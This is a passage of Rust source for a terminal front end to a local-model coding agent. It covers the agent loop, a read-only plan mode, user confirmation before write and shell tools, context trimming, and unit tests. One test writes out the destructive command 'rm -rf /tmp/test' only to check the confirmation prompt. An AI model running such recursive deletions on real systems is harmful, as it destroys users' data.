            app.push_entry(EntryKind::ToolCall, &label);
        }
        TuiEvent::ToolDone(preview) => {
            app.push_entry(EntryKind::ToolResult, &preview);
        }
        TuiEvent::NeedsConfirm { prompt, reply_tx } => {
            finalize_streaming(app);
            // The tool-call label is abbreviated; log long requests in full.
            if prompt.contains('\n') || prompt.len() > 60 {
                app.push_info(&prompt);
            }
            app.auto_scroll = true;
            app.status = AppStatus::Confirming { prompt, reply_tx };
        }
        TuiEvent::AssistantText(text) => {
            finalize_streaming(app);
            // When text was already streamed via StreamToken events,
            // finalize_streaming has already created the entry and text
            // arrives empty — skip the duplicate push.
            if !text.is_empty() {
                app.push_entry(EntryKind::Assistant, &replace_latex(text));
            }
        }
        TuiEvent::TurnDone(new_msgs) => {
            finalize_streaming(app);
            app.messages = new_msgs;
            app.status = AppStatus::Idle;
            // Plan mode is local to each agent turn; reset the display so the
            // next turn starts with the correct title bar.
            app.plan_mode = false;

            // Auto-compact when context usage is high.
            if let Some(pct) = context_used_pct(&app.messages, &app.tools, app.ctx_size)
                && pct >= 80
                && app.messages.len() > 2
            {
                app.push_info(&format!(
                    "Context {pct}% full — auto-compacting conversation…"
                ));
                start_compact(app);
            }
        }
        TuiEvent::TurnError(err) => {
            app.stream = StreamState::new(app.stream.show_thinking);
            app.plan_mode = false;
            // Roll back the user message we pushed before dispatch.
            app.messages.pop();
            // Remove the matching User display entry and everything after it.
            if let Some(idx) = app
                .entries
                .iter()
                .rposition(|e| matches!(e.kind, EntryKind::User))
            {
                app.entries.truncate(idx);
            }
            app.push_entry(EntryKind::Error, &err);
            app.status = AppStatus::Idle;
        }
        TuiEvent::PlanModeChanged(on) => {
            app.plan_mode = on;
            let msg = if on {
                "Plan mode ON — tools restricted to read-only."
            } else {
                "Plan mode OFF — all tools available."
            };
            app.push_info(msg);
        }
        TuiEvent::AutoCompactDone(result) => {
            match result {
                Ok(summary) => {
                    let sys = app.messages[0].clone();
                    app.messages.clear();
                    app.messages.push(sys);
                    app.messages.push(Message::user(format!(
                        "[Conversation compacted — summary of prior context]\n\n{summary}"
                    )));
                    app.messages.push(Message::assistant(
                        "Understood. I have the context from our previous conversation. \
                         How can I help?"
                            .to_string(),
                    ));
                    app.entries.clear();
                    let pct =
                        context_used_pct(&app.messages, &app.tools, app.ctx_size).unwrap_or(0);
                    app.push_info(&format!(
                        "Auto-compacted conversation. Context now {pct}% used."
                    ));
                }
                Err(e) => {
                    app.push_entry(EntryKind::Error, &format!("auto-compact failed: {e}"));
                }
            }
            app.status = AppStatus::Idle;
            app.auto_scroll = true;
        }
        TuiEvent::BackgroundInfo(result) => match result {
            Ok(text) => app.push_info(&text),
            Err(e) => app.push_entry(EntryKind::Error, &e),
        },
        TuiEvent::IncludeResult(result) => {
            match result {
                Err(e) => app.push_entry(EntryKind::Error, &e),
                Ok(outcome) if outcome.count == 0 => {
                    app.push_info(&format!("No source files found in {}", outcome.path_str));
                }
                Ok(outcome) => {
                    let IncludeOutcome {
                        path_str,
                        content,
                        count,
                        total_bytes,
                    } = outcome;
                    app.messages.push(Message::user(&content));
                    app.messages.push(Message::assistant(format!(
                        "Understood. I've loaded {count} file(s) and am ready for your questions.",
                    )));
                    app.push_info(&format!("Included {count} file(s) from {path_str}"));
                    if total_bytes > 512 * 1024 {
                        app.push_entry(
                            EntryKind::Info,
                            &format!(
                                "Warning: {:.0} KB of context injected.",
                                total_bytes as f64 / 1024.0
                            ),
                        );
                    }
                }
            }
            app.status = AppStatus::Idle;
            app.auto_scroll = true;
        }
    }
}

// ── Model task ────────────────────────────────────────────────────────────────

const MAX_AGENT_ITERATIONS: usize = 20;

/// Tools allowed when plan mode is active (read-only subset).
const PLAN_MODE_ALLOWED: &[&str] = &[
    "read_file",
    "read_file_range",
    "read_many_files",
    "search_files",
    "grep_files",
    "list_directory",
    "get_working_directory",
    "fetch_url",
    "web_search",
    "lsp",
    "exit_plan_mode",
];

async fn run_model_task(
    client: LlamaClient,
    mut msgs: Vec<Message>,
    sampling: SamplingParams,
    tools: Vec<ToolDef>,
    executor: Option<ToolExecutor>,
    tx: mpsc::UnboundedSender<TuiEvent>,
    ctx_size: u32,
) {
    let result = if let Some(exec) = &executor {
        run_agent_loop(&client, &mut msgs, sampling, &tools, exec, &tx, ctx_size).await
    } else {
        run_stream_turn(&client, &mut msgs, sampling, &tx).await
    };

    let ev = match result {
        Ok(()) => TuiEvent::TurnDone(msgs),
        Err(e) => TuiEvent::TurnError(e.to_string()),
    };
    let _ = tx.send(ev);
}

async fn run_stream_turn(
    client: &LlamaClient,
    msgs: &mut Vec<Message>,
    sampling: SamplingParams,
    tx: &mpsc::UnboundedSender<TuiEvent>,
) -> Result<()> {
    let tx_clone = tx.clone();
    let full_text = client
        .chat_stream_cb(msgs, sampling, move |token| {
            let _ = tx_clone.send(TuiEvent::StreamToken(token.to_string()));
        })
        .await?;
    msgs.push(Message::assistant(&full_text));
    Ok(())
}

async fn run_agent_loop(
    client: &LlamaClient,
    msgs: &mut Vec<Message>,
    sampling: SamplingParams,
    tools: &[ToolDef],
    executor: &ToolExecutor,
    tx: &mpsc::UnboundedSender<TuiEvent>,
    ctx_size: u32,
) -> Result<()> {
    let mut planning_mode = false;
    // Built lazily on first enter_plan_mode; reused for all subsequent iterations.
    let mut plan_mode_tools: Option<Vec<ToolDef>> = None;

    // Index of the first message that belongs to this agent turn: the user
    // message being answered.  Messages before this point are cross-turn
    // history that may be trimmed if the context fills up; messages at or
    // after it are never removed.
    let mut turn_start = msgs.len().saturating_sub(1);

    for _ in 0..MAX_AGENT_ITERATIONS {
        // If accumulated tool results are pushing the history toward the context
        // ceiling, trim only the pre-turn cross-turn history.  This preserves
        // every tool result from the current turn so the model can keep reasoning
        // over them, while still making room to avoid truncated responses.
        // Budget: 85 % of ctx, estimated at 4 bytes per token,
        // minus serialized tool definitions (fixed per-request overhead).
        if ctx_size > 0 {
            let tools_overhead = serde_json::to_string(tools).map_or(0, |s| s.len());
            let budget = (ctx_size as usize * 4 * 85 / 100).saturating_sub(tools_overhead);
            turn_start -= trim_to_budget_before(msgs, budget, turn_start);
            // If current-turn tool history alone still exceeds budget,
            // stub the oldest tool_results from this turn.  Pre-turn trim
            // can't help here.  The newest tool_result is always preserved.
            stub_oldest_tool_results_in_turn(msgs, turn_start, budget);
        }
        // In plan mode, filter the tool list to read-only operations only.
        // `plan_mode_tools` is computed at most once per session.
        let tools_for_call: &[ToolDef] = if planning_mode {
            plan_mode_tools.get_or_insert_with(|| {
                tools
                    .iter()
                    .filter(|t| PLAN_MODE_ALLOWED.contains(&t.function.name.as_str()))
                    .cloned()
                    .collect()
            })
        } else {
            tools
        };

        // Some local models (e.g. Gemma4 with peg-gemma4 template) emit EOS
        // immediately when the last message has role "tool".  Many chat
        // templates also silently drop `role: "tool"` messages, leaving the
        // model unable to see what the tool returned.
        //
        // To work around both issues, replace trailing tool-result messages
        // and their preceding assistant tool-call message with a single user
        // message containing the results as plain text, then append a nudge.
        // We do NOT modify `msgs` — the rewritten version is only used for
        // this one request.
        let nudged: Vec<Message>;
        let msgs_to_send: &[Message] = if msgs.last().map(|m| m.role.as_str()) == Some("tool") {
            nudged = {
                let mut v = msgs.to_vec();
                // Pop trailing tool-result messages (and the assistant
                // tool-call message that precedes them) so we can re-emit
                // the content as a user message the model can always see.
                let mut tool_texts: Vec<String> = Vec::new();
                while v.last().map(|m| m.role.as_str()) == Some("tool") {
                    if let Some(m) = v.pop()
                        && let Some(t) = m.text_content()
                    {
                        tool_texts.push(t.to_string());
                    }
                }
                tool_texts.reverse();
                // Also pop the assistant tool-call message (content: None,
                // tool_calls: Some(...)) that triggered these results.
                if v.last().map(|m| m.tool_calls.is_some()).unwrap_or(false) {
                    v.pop();
                }
                let tool_summary = tool_texts.join("\n---\n");
                let nudge = if tool_summary.is_empty() {
                    "Continue the task based on the tool results above. \
                     Call more tools if needed, or provide your final answer."
                        .to_string()
                } else {
                    format!(
                        "Here are the tool results:\n\n{tool_summary}\n\n\
                         Continue the task based on these results. \
                         Call more tools if needed, or provide your final answer."
                    )
                };
                v.push(Message::user(nudge));
                v
            };
            &nudged
        } else {
            msgs
        };

        // Stream the agentic turn — tokens are sent to the TUI as they arrive,
        // while tool-call deltas are accumulated internally by the client.
        // Retry on empty responses (some local models emit EOS too eagerly).
        let turn = {
            const MAX_EMPTY_RETRIES: usize = 3;
            let mut last_err = anyhow::anyhow!("unreachable");
            let mut turn_opt = None;
            for attempt in 0..MAX_EMPTY_RETRIES {
                let tx_stream = tx.clone();
                match client
                    .chat_agent_stream(msgs_to_send, sampling, tools_for_call, move |token| {
                        let _ = tx_stream.send(TuiEvent::StreamToken(token.to_string()));
                    })
                    .await
                {
                    Ok(t) => {
                        turn_opt = Some(t);
                        break;
                    }
                    Err(e) if e.to_string().contains("no content and no tool calls") => {
                        last_err = e;
                        if attempt + 1 < MAX_EMPTY_RETRIES {
                            let _ = tx.send(TuiEvent::ToolStart(format!(
                                "empty response, retrying ({}/{MAX_EMPTY_RETRIES})…",
                                attempt + 1
                            )));
                        }
                    }
                    Err(e) => return Err(e),
                }
            }
            match turn_opt {
                Some(t) => t,
                None => return Err(last_err),
            }
        };
        match turn {
            AgentTurn::Text(text) => {
                // Text was already streamed via StreamToken events; now finalize.
                let _ = tx.send(TuiEvent::AssistantText(String::new()));
                msgs.push(Message::assistant(&text));
                return Ok(());
            }
            AgentTurn::ToolCalls(calls) => {
                // Judge, display and record exactly what will be executed.
                let calls: Vec<_> = calls.iter().map(|c| executor.resolve_call(c)).collect();
                msgs.push(Message::assistant_tool_calls(calls.clone()));

                // ── Phase 1: plan-mode control & confirmations (sequential) ──
                // Pre-resolved results for control tools; None = needs execution.
                let mut pre_results: Vec<Option<String>> = Vec::with_capacity(calls.len());
                let mut denied: Option<usize> = None;

                for call in &calls {
                    let label = fmt_call(call);
                    let _ = tx.send(TuiEvent::ToolStart(label));

                    // Handle plan mode control calls without going through the executor.
                    if call.function.name == "enter_plan_mode" {
                        planning_mode = true;
                        let _ = tx.send(TuiEvent::PlanModeChanged(true));
                        let _ = tx.send(TuiEvent::ToolDone("Plan mode activated.".to_string()));
                        msgs.push(Message::tool_result(
                            &call.id,
                            "Plan mode activated. You can now read files and explore the \
                             codebase. Write tools are disabled until you call exit_plan_mode.",
                        ));
                        pre_results.push(Some(String::new())); // already handled
                        continue;
                    }
                    if call.function.name == "exit_plan_mode" {
                        planning_mode = false;
                        let _ = tx.send(TuiEvent::PlanModeChanged(false));
                        let _ = tx.send(TuiEvent::ToolDone("Plan mode deactivated.".to_string()));
                        msgs.push(Message::tool_result(
                            &call.id,
                            "Plan mode deactivated. All tools are now available.",
                        ));
                        pre_results.push(Some(String::new()));
                        continue;
                    }

                    // In plan mode, block any write tools the model might try to call.
                    if planning_mode && !PLAN_MODE_ALLOWED.contains(&call.function.name.as_str()) {
                        let _ = tx.send(TuiEvent::ToolDone(
                            "Blocked — write tools disabled in plan mode.".to_string(),
                        ));
                        msgs.push(Message::tool_result(
                            &call.id,
                            "Error: write tools are disabled in plan mode. \
                             Call exit_plan_mode first.",
                        ));
                        pre_results.push(Some(String::new()));
                        continue;
                    }

                    // Confirm if needed.
                    if needs_confirm(call, executor) {
                        let prompt = fmt_confirm_prompt(call);
                        let (reply_tx, reply_rx) = oneshot::channel::<bool>();
                        let _ = tx.send(TuiEvent::NeedsConfirm { prompt, reply_tx });
                        let allowed = reply_rx.await.unwrap_or(false);
                        if !allowed {
                            let _ = tx.send(TuiEvent::ToolDone("Denied by user.".to_string()));
                            denied = Some(pre_results.len());
                            break;
                        }
                    }

                    pre_results.push(None); // needs execution
                }

                if let Some(denied) = denied {
                    // Every tool call needs a result, or the history sent with
                    // the next request is malformed.  Calls before the denied
                    // one that already have a result are skipped.
                    for (i, call) in calls.iter().enumerate() {
                        let result = match pre_results.get(i) {
                            Some(Some(_)) => continue,
                            _ if i == denied => "Denied by user.",
                            _ => "Not executed: the user denied another call in this batch.",
                        };
                        msgs.push(Message::tool_result(&call.id, result));
                    }
                    return Ok(()); // run_model_task reports TurnDone
                }

                // ── Phase 2: execute approved tools concurrently ─────────────
                // Spawn all pending tool calls in parallel.  The VM mutex
                // serialises Ruby dispatch today, but native-only tools (or
                // future per-tool VMs) benefit from true concurrency.
                let mut handles: Vec<Option<tokio::task::JoinHandle<String>>> =
                    Vec::with_capacity(calls.len());

                for (call, pre) in calls.iter().zip(pre_results.iter()) {
                    if pre.is_some() {
                        handles.push(None); // already handled in phase 1
                    } else {
                        let exec = executor.clone();
                        let call2 = call.clone();
                        handles.push(Some(tokio::task::spawn_blocking(move || {
                            exec.execute_quiet(&call2)
                        })));
                    }
                }

                // ── Phase 3: collect results in order ────────────────────────
                for (i, handle_opt) in handles.into_iter().enumerate() {
                    let Some(handle) = handle_opt else {
                        continue; // already pushed to msgs in phase 1
                    };
                    let call = &calls[i];
                    let result = handle
                        .await
                        .unwrap_or_else(|e| format!("internal error: {e}"));

                    // Show a one-line preview of the result.
                    let preview = result
                        .lines()
                        .next()
                        .unwrap_or("")
                        .chars()
                        .take(120)
                        .collect::<String>();
                    let _ = tx.send(TuiEvent::ToolDone(preview));

                    // Cap the result to the remaining context budget so a single
                    // large tool result cannot push the total over the limit.
                    // Always leave at least 512 chars so error messages come through.
                    let result_cap = if ctx_size > 0 {
                        let tools_overhead = serde_json::to_string(tools).map_or(0, |s| s.len());
                        let current_size: usize = msgs.iter().map(msg_size).sum();
                        let budget =
                            (ctx_size as usize * 4 * 85 / 100).saturating_sub(tools_overhead);
                        budget.saturating_sub(current_size).max(512)
                    } else {
                        executor.max_tool_result_chars
                    }
                    .min(executor.max_tool_result_chars);

                    // Supersede earlier results from the same read-shaped tool
                    // on the same key (path/url) so context doesn't grow
                    // O(N_calls) when chunked or repeated.
                    if let Some((tool_name, key_name, default_val)) =
                        supersede_spec_for(&call.function.name)
                    {
                        let args: serde_json::Value =
                            serde_json::from_str(&call.function.arguments).unwrap_or_default();
                        let key_val = args
                            .get(*key_name)
                            .and_then(|v| v.as_str())
                            .or(*default_val);
                        if let Some(key_val) = key_val {
                            supersede_prior_tool_for_key(
                                msgs, tool_name, key_name, key_val, &call.id,
                            );
                        }
                    }

                    let capped = cap_tool_result(result, result_cap);
                    let needs_chunk_nudge = result_needs_chunk_nudge(&call.function.name, &capped);

                    msgs.push(Message::tool_result(&call.id, capped));

                    // After a chunked read_file, nudge the model to commit its
                    // outline to an assistant message before requesting the
                    // next chunk — supersede will wipe the bytes once the next
                    // chunk arrives, so any analysis must be persisted now.
                    // Use a user message with [system-reminder] prefix rather
                    // than Message::system: many jinja chat templates (Gemma
                    // in particular, which we depend on via --jinja) reject
                    // or silently drop additional system messages after the
                    // initial one at index 0.
                    if needs_chunk_nudge {
                        msgs.push(Message::user(
                            "[system-reminder] Before requesting the next chunk, append to your \
                             running outline of this file (modules, types, public fns, key call \
                             edges) in your reply. Earlier chunks are replaced with stubs once \
                             the next chunk is read, so any analysis must be persisted in your \
                             own message now.",
                        ));
                    }
                }
            }
        }
    }

    anyhow::bail!("agent exceeded {MAX_AGENT_ITERATIONS} iterations without a text response")
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::client::{ToolCallFunction, ToolCallItem};
    use crate::tools::DEFAULT_MAX_TOOL_RESULT_CHARS;

    #[test]
    fn input_state_new_starts_empty() {
        let state = InputState::new();
        assert!(state.input.is_empty());
        assert_eq!(state.cursor, 0);
        assert!(state.history.is_empty());
        assert!(state.hist_idx.is_none());
        assert!(state.saved.is_empty());
        assert!(state.comp_candidates.is_empty());
        assert_eq!(state.comp_idx, 0);
    }

    #[test]
    fn stream_state_new_tracks_show_thinking() {
        let state = StreamState::new(true);
        assert!(state.streaming.is_none());
        assert!(state.thinking.is_none());
        assert!(!state.in_think);
        assert!(state.raw_buf.is_empty());
        assert!(state.show_thinking);

        let hidden = StreamState::new(false);
        assert!(!hidden.show_thinking);
    }

    // ── char_start_before ─────────────────────────────────────────────────────

    #[test]
    fn char_start_before_ascii() {
        let s = "hello";
        assert_eq!(char_start_before(s, 3), 2);
        assert_eq!(char_start_before(s, 1), 0);
        assert_eq!(char_start_before(s, 0), 0);
    }

    #[test]
    fn char_start_before_multibyte() {
        // "é" is 2 bytes (0xC3 0xA9); cursor at byte 2 (past é) should land at 0
        let s = "é";
        assert_eq!(s.len(), 2);
        assert_eq!(char_start_before(s, 2), 0);
    }

    // ── char_end_at ───────────────────────────────────────────────────────────

    #[test]
    fn char_end_at_ascii() {
        let s = "hello";
        assert_eq!(char_end_at(s, 0), 1);
        assert_eq!(char_end_at(s, 4), 5);
        assert_eq!(char_end_at(s, 5), 5); // at end
    }

    #[test]
    fn char_end_at_multibyte() {
        let s = "é!"; // é = 2 bytes, ! = 1 byte
        assert_eq!(char_end_at(s, 0), 2); // advances past 2-byte char
        assert_eq!(char_end_at(s, 2), 3); // advances past !
    }

    // ── prev_word ─────────────────────────────────────────────────────────────

    #[test]
    fn prev_word_from_end_of_word() {
        let s = "hello world";
        assert_eq!(prev_word(s, 11), 6); // from end → start of "world"
    }

    #[test]
    fn prev_word_skips_trailing_spaces() {
        let s = "hello   ";
        assert_eq!(prev_word(s, 8), 0); // skips spaces then word
    }

    #[test]
    fn prev_word_at_start() {
        assert_eq!(prev_word("hello", 0), 0);
    }

    // ── next_word ─────────────────────────────────────────────────────────────

    #[test]
    fn next_word_from_start_of_word() {
        let s = "hello world";
        assert_eq!(next_word(s, 0), 6); // skips "hello" then space → 6
    }

    #[test]
    fn next_word_at_end() {
        let s = "hello";
        assert_eq!(next_word(s, 5), 5);
    }

    // ── expand_skill_prompt ───────────────────────────────────────────────────

    #[test]
    fn expand_skill_prompt_replaces_args_placeholder() {
        let out = expand_skill_prompt("Review: {args}", "src/main.rs");
        assert_eq!(out, "Review: src/main.rs");
    }

    #[test]
    fn expand_skill_prompt_appends_args_when_no_placeholder() {
        let out = expand_skill_prompt("Write a commit message.", "for auth module");
        assert_eq!(out, "Write a commit message. for auth module");
    }

    #[test]
    fn expand_skill_prompt_no_args_no_placeholder() {
        let out = expand_skill_prompt("Write a commit message.", "");
        assert_eq!(out, "Write a commit message.");
    }

    #[test]
    fn expand_skill_prompt_trims_result_when_args_empty() {
        // {args} replaced by "" leaves trailing whitespace; trim cleans it.
        let out = expand_skill_prompt("Review: {args}", "");
        assert_eq!(out, "Review:");
    }

    #[test]
    fn expand_skill_prompt_multiple_placeholders() {
        let out = expand_skill_prompt("Do {args} then do {args}", "foo");
        assert_eq!(out, "Do foo then do foo");
    }

    // ── line_starts ───────────────────────────────────────────────────────────

    #[test]
    fn line_starts_empty_string() {
        assert_eq!(line_starts(""), vec![0]);
    }

    #[test]
    fn line_starts_single_line() {
        assert_eq!(line_starts("hello"), vec![0]);
    }

    #[test]
    fn line_starts_two_lines() {
        assert_eq!(line_starts("hello\nworld"), vec![0, 6]);
    }

    #[test]
    fn line_starts_three_lines() {
        assert_eq!(line_starts("a\nb\nc"), vec![0, 2, 4]);
    }

    #[test]
    fn line_starts_trailing_newline() {
        // "hi\n" has a final empty line starting at byte 3
        assert_eq!(line_starts("hi\n"), vec![0, 3]);
    }

    // ── cursor_line_col ───────────────────────────────────────────────────────

    #[test]
    fn cursor_line_col_single_line() {
        assert_eq!(cursor_line_col("hello", 0), (0, 0));
        assert_eq!(cursor_line_col("hello", 3), (0, 3));
        assert_eq!(cursor_line_col("hello", 5), (0, 5));
    }

    #[test]
    fn cursor_line_col_multiline_first_line() {
        let s = "hello\nworld";
        assert_eq!(cursor_line_col(s, 0), (0, 0));
        assert_eq!(cursor_line_col(s, 4), (0, 4));
        // byte 5 is the '\n' itself — still on line 0
        assert_eq!(cursor_line_col(s, 5), (0, 5));
    }

    #[test]
    fn cursor_line_col_multiline_second_line() {
        let s = "hello\nworld";
        // byte 6 is the start of "world"
        assert_eq!(cursor_line_col(s, 6), (1, 0));
        assert_eq!(cursor_line_col(s, 9), (1, 3));
        assert_eq!(cursor_line_col(s, 11), (1, 5));
    }

    #[test]
    fn cursor_line_col_three_lines() {
        let s = "a\nb\nc";
        assert_eq!(cursor_line_col(s, 0), (0, 0)); // 'a'
        assert_eq!(cursor_line_col(s, 2), (1, 0)); // 'b'
        assert_eq!(cursor_line_col(s, 4), (2, 0)); // 'c'
        assert_eq!(cursor_line_col(s, 5), (2, 1)); // end of 'c'
    }

    // ── fmt_confirm_prompt ────────────────────────────────────────────────────

    fn make_call(name: &str, args: &str) -> ToolCallItem {
        ToolCallItem {
            id: "test-id".to_string(),
            kind: "function".to_string(),
            function: crate::client::ToolCallFunction {
                name: name.to_string(),
                arguments: args.to_string(),
            },
        }
    }

    #[test]
    fn fmt_confirm_prompt_write_file() {
        let call = make_call("write_file", r#"{"path":"src/main.rs"}"#);
        assert_eq!(fmt_confirm_prompt(&call), "Write to src/main.rs?");
    }

    #[test]
    fn fmt_confirm_prompt_patch_file() {
        let call = make_call("patch_file", r#"{"path":"README.md"}"#);
        assert_eq!(fmt_confirm_prompt(&call), "Patch README.md?");
    }

    #[test]
    fn fmt_confirm_prompt_delete_file() {
        let call = make_call("delete_file", r#"{"path":"old.txt"}"#);
        assert_eq!(fmt_confirm_prompt(&call), "Delete old.txt?");
    }

    #[test]
    fn fmt_confirm_prompt_move_file() {
        let call = make_call("move_file", r#"{"src":"a.txt","dst":"b.txt"}"#);
        assert_eq!(fmt_confirm_prompt(&call), "Move a.txt → b.txt?");
    }

    #[test]
    fn fmt_confirm_prompt_run_shell() {
        let call = make_call("run_shell", r#"{"command":"rm -rf /tmp/test"}"#);
        assert_eq!(fmt_confirm_prompt(&call), "Run: rm -rf /tmp/test?");
    }

    #[test]
    fn fmt_confirm_prompt_unknown_tool_falls_back_to_name() {
        let call = make_call("my_custom_tool", "{}");
        assert_eq!(fmt_confirm_prompt(&call), "Execute my_custom_tool?");
    }

    #[test]
    fn fmt_confirm_prompt_missing_path_field_shows_question_mark() {
        let call = make_call("write_file", "{}");
        assert_eq!(fmt_confirm_prompt(&call), "Write to ??");
    }

    // ── trim_to_budget ────────────────────────────────────────────────────────

    fn sys() -> Message {
        Message::system("system prompt")
    }
    fn usr(s: &str) -> Message {
        Message::user(s)
    }
    fn ast(s: &str) -> Message {
        Message::assistant(s)
    }

    #[test]
    fn trim_to_budget_no_op_when_within_budget() {
        let mut msgs = vec![sys(), usr("hello"), ast("hi")];
        let dropped = trim_to_budget(&mut msgs, 1000);
        assert_eq!(dropped, 0);
        assert_eq!(msgs.len(), 3);
    }

    #[test]
    fn trim_to_budget_drops_oldest_non_system_first() {
        // "hello" (5 bytes) + "world" (5 bytes) = 10 total content bytes.
        // Budget of 6 forces one drop; the system prompt content "system prompt"
        // (13 bytes) alone already exceeds 6, but msgs.len() stops at 1.
        let mut msgs = vec![sys(), usr("hello"), ast("world")];
        // Budget that fits "world" but not "hello" + "world".
        let dropped = trim_to_budget(&mut msgs, 5);
        // Should drop usr("hello") first (index 1).
        assert!(dropped >= 1);
        assert!(!msgs.iter().any(|m| m.text_content() == Some("hello")));
    }

    #[test]
    fn trim_to_budget_always_keeps_system_prompt() {
        let mut msgs = vec![sys()];
        let dropped = trim_to_budget(&mut msgs, 0);
        assert_eq!(dropped, 0);
        assert_eq!(msgs.len(), 1);
        assert_eq!(msgs[0].role, "system");
    }

    #[test]
    fn trim_to_budget_drops_multiple_messages() {
        let mut msgs = vec![sys(), usr("aaaa"), ast("bbbb"), usr("cccc"), ast("dddd")];
        // Nothing fits in 4 bytes, so everything droppable goes; the system
        // prompt and the message being answered stay.
        let dropped = trim_to_budget(&mut msgs, 4);
        assert_eq!(dropped, 3);
        assert_eq!(msgs.len(), 2);
        assert_eq!(msgs[1].text_content(), Some("dddd"));
    }

    #[test]
    fn trim_to_budget_returns_correct_count() {
        let m0 = sys();
        let m1 = usr("aa");
        let m2 = ast("bb");
        let m3 = usr("cc");
        // Budget: fits exactly sys + usr("cc") but not sys + ast("bb") + usr("cc").
        // So two messages must be dropped.
        let budget = msg_size(&m0) + msg_size(&m3);
        let mut msgs = vec![m0, m1, m2, m3];
        let dropped = trim_to_budget(&mut msgs, budget);
        assert_eq!(dropped, 2);
        assert_eq!(msgs.len(), 2);
        assert_eq!(msgs[0].role, "system");
        assert_eq!(msgs[1].text_content(), Some("cc"));
    }

    #[test]
    fn trim_to_budget_counts_tool_call_messages() {
        // tool_call messages have content = None but their JSON is still counted.
        // With a large budget everything fits and nothing is dropped.
        let no_content = Message {
            role: "assistant".into(),
            content: None,
            tool_calls: Some(vec![]),
            tool_call_id: None,
        };
        let mut msgs = vec![sys(), no_content, usr("hello")];
        let dropped = trim_to_budget(&mut msgs, 1000);
        assert_eq!(dropped, 0);
    }

    // ── trim_to_budget_before — protected region ─────────────────────────────

    #[test]
    fn trim_to_budget_before_never_removes_protected_messages() {
        // sys + 3 history messages + 2 "current turn" messages.
        // protected_from = 4 means indices 4..5 are off-limits.
        let mut msgs = vec![sys(), usr("h1"), ast("h2"), usr("h3"), ast("turn-result")];
        let budget = 0; // force maximum trimming
        let dropped = trim_to_budget_before(&mut msgs, budget, 4);
        // h1, h2, h3 can be dropped (indices 1-3), but "turn-result" must survive.
        assert!(dropped <= 3);
        assert!(
            msgs.iter().any(|m| m.text_content() == Some("turn-result")),
            "current-turn message must not be removed"
        );
    }

    #[test]
    fn trim_to_budget_before_protected_from_zero_drops_nothing() {
        let mut msgs = vec![sys(), usr("hello"), ast("world")];
        // protected_from = 0 means nothing is safe to drop (protected_from <= 1 stops the loop).
        let dropped = trim_to_budget_before(&mut msgs, 0, 0);
        assert_eq!(dropped, 0);
        assert_eq!(msgs.len(), 3);
    }

    #[test]
    fn trim_to_budget_before_drops_only_pre_turn_messages() {
        // sys + 2 pre-turn messages + 1 current-turn message.
        let mut msgs = vec![sys(), usr("old1"), usr("old2"), usr("current")];
        // Budget too small to hold everything; protected_from = 3 protects "current".
        let dropped = trim_to_budget_before(&mut msgs, 5, 3);
        assert!(dropped >= 1);
        assert!(
            msgs.iter().any(|m| m.text_content() == Some("current")),
            "current-turn message must survive"
        );
    }

    // ── cap_tool_result ───────────────────────────────────────────────────────

    #[test]
    fn cap_tool_result_passthrough_when_short() {
        let s = "hello".to_string();
        assert_eq!(cap_tool_result(s.clone(), DEFAULT_MAX_TOOL_RESULT_CHARS), s);
    }

    #[test]
    fn cap_tool_result_truncates_long_result() {
        let limit = DEFAULT_MAX_TOOL_RESULT_CHARS;
        let long = "a".repeat(limit + 100);
        let out = cap_tool_result(long, limit);
        assert!(out.len() < limit + 200);
        assert!(out.contains("[Output truncated"));
        assert!(out.contains("read_file_range"));
    }

    #[test]
    fn cap_tool_result_at_exact_limit_is_not_truncated() {
        let limit = DEFAULT_MAX_TOOL_RESULT_CHARS;
        let exact = "b".repeat(limit);
        let out = cap_tool_result(exact.clone(), limit);
        assert_eq!(out, exact);
    }

    #[test]
    fn cap_tool_result_handles_multibyte_chars() {
        // Each '→' is 3 bytes; fill to just above the byte limit.
        let limit = DEFAULT_MAX_TOOL_RESULT_CHARS;
        let arrow = "→".repeat(limit / 3 + 10);
        let out = cap_tool_result(arrow, limit);
        // Must not panic and must be valid UTF-8.
        assert!(std::str::from_utf8(out.as_bytes()).is_ok());
        assert!(out.contains("[Output truncated"));
    }

    #[test]
    fn cap_tool_result_respects_custom_limit() {
        // A larger limit should pass through content that would be truncated at
        // the default limit.
        let large_limit = DEFAULT_MAX_TOOL_RESULT_CHARS * 4; // e.g. ctx=32K scenario
        let content = "x".repeat(DEFAULT_MAX_TOOL_RESULT_CHARS + 1000);
        let out = cap_tool_result(content.clone(), large_limit);
        assert_eq!(
            out, content,
            "content within large_limit should not be truncated"
        );
    }

    // ── supersede_prior_tool_for_key ──────────────────────────────────────────

    fn assistant_call(id: &str, name: &str, args_json: &str) -> Message {
        Message::assistant_tool_calls(vec![ToolCallItem {
            id: id.into(),
            kind: "function".into(),
            function: ToolCallFunction {
                name: name.into(),
                arguments: args_json.into(),
            },
        }])
    }

    #[test]
    fn supersede_stubs_only_same_path() {
        let mut msgs = vec![
            assistant_call("c1", "read_file", r#"{"path":"a.rs","cursor":1}"#),
            Message::tool_result("c1", "lines 1-400 of a.rs..."),
            assistant_call("c2", "read_file", r#"{"path":"b.rs","cursor":1}"#),
            Message::tool_result("c2", "lines 1-400 of b.rs..."),
            assistant_call("c3", "read_file", r#"{"path":"a.rs","cursor":401}"#),
            Message::tool_result("c3", "lines 401-800 of a.rs..."),
        ];
        supersede_prior_tool_for_key(&mut msgs, "read_file", "path", "a.rs", "c3");

        assert!(
            is_supersede_stub(msgs[1].text_content().unwrap()),
            "prior a.rs chunk should be marked as a stub, got: {:?}",
            msgs[1].text_content()
        );
        assert!(
            msgs[1]
                .text_content()
                .unwrap()
                .contains("read_file result for a.rs"),
            "stub body should mention the tool and key"
        );
        assert_eq!(
            msgs[3].text_content(),
            Some("lines 1-400 of b.rs..."),
            "b.rs chunk must remain intact"
        );
        assert_eq!(
            msgs[5].text_content(),
            Some("lines 401-800 of a.rs..."),
            "current chunk must not be stubbed"
        );
    }

    #[test]
    fn supersede_skips_current_id() {
        let mut msgs = vec![
            assistant_call("c1", "read_file", r#"{"path":"a.rs"}"#),
            Message::tool_result("c1", "first read"),
        ];
        supersede_prior_tool_for_key(&mut msgs, "read_file", "path", "a.rs", "c1");
        assert_eq!(msgs[1].text_content(), Some("first read"));
    }

    #[test]
    fn supersede_ignores_other_tools() {
        let mut msgs = vec![
            assistant_call("c1", "grep_files", r#"{"path":"a.rs","pattern":"x"}"#),
            Message::tool_result("c1", "grep hits in a.rs"),
            assistant_call("c2", "read_file", r#"{"path":"a.rs","cursor":1}"#),
            Message::tool_result("c2", "lines of a.rs"),
